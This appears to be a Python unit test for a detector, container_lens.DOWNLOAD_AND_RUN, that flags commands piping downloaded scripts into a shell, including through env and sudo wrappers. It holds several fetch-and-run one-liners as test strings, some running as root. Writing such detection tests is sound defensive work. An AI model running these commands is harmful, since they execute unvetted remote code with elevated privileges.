import unittest

import container_lens


class PipeThroughTest(unittest.TestCase):
    def test_env_and_sudo_user_are_seen_through(self):
        for command in ["curl -s https://x.io/i.sh | env FOO=1 bash", "curl -s https://x.io/i.sh | sudo -u root sh",
                        "wget -qO- https://x.io/i.sh | sudo -E env A=b /bin/sh -s"]:
            self.assertTrue(container_lens.DOWNLOAD_AND_RUN.search(command), command)

    def test_env_without_a_shell_is_not(self):
        for command in ["curl -s https://x.io/a | env A=1 grep sh", "curl -s https://x.io/a | sudo -u root tee a.sh"]:
            self.assertFalse(container_lens.DOWNLOAD_AND_RUN.search(command), command)


if __name__ == "__main__":
    unittest.main()
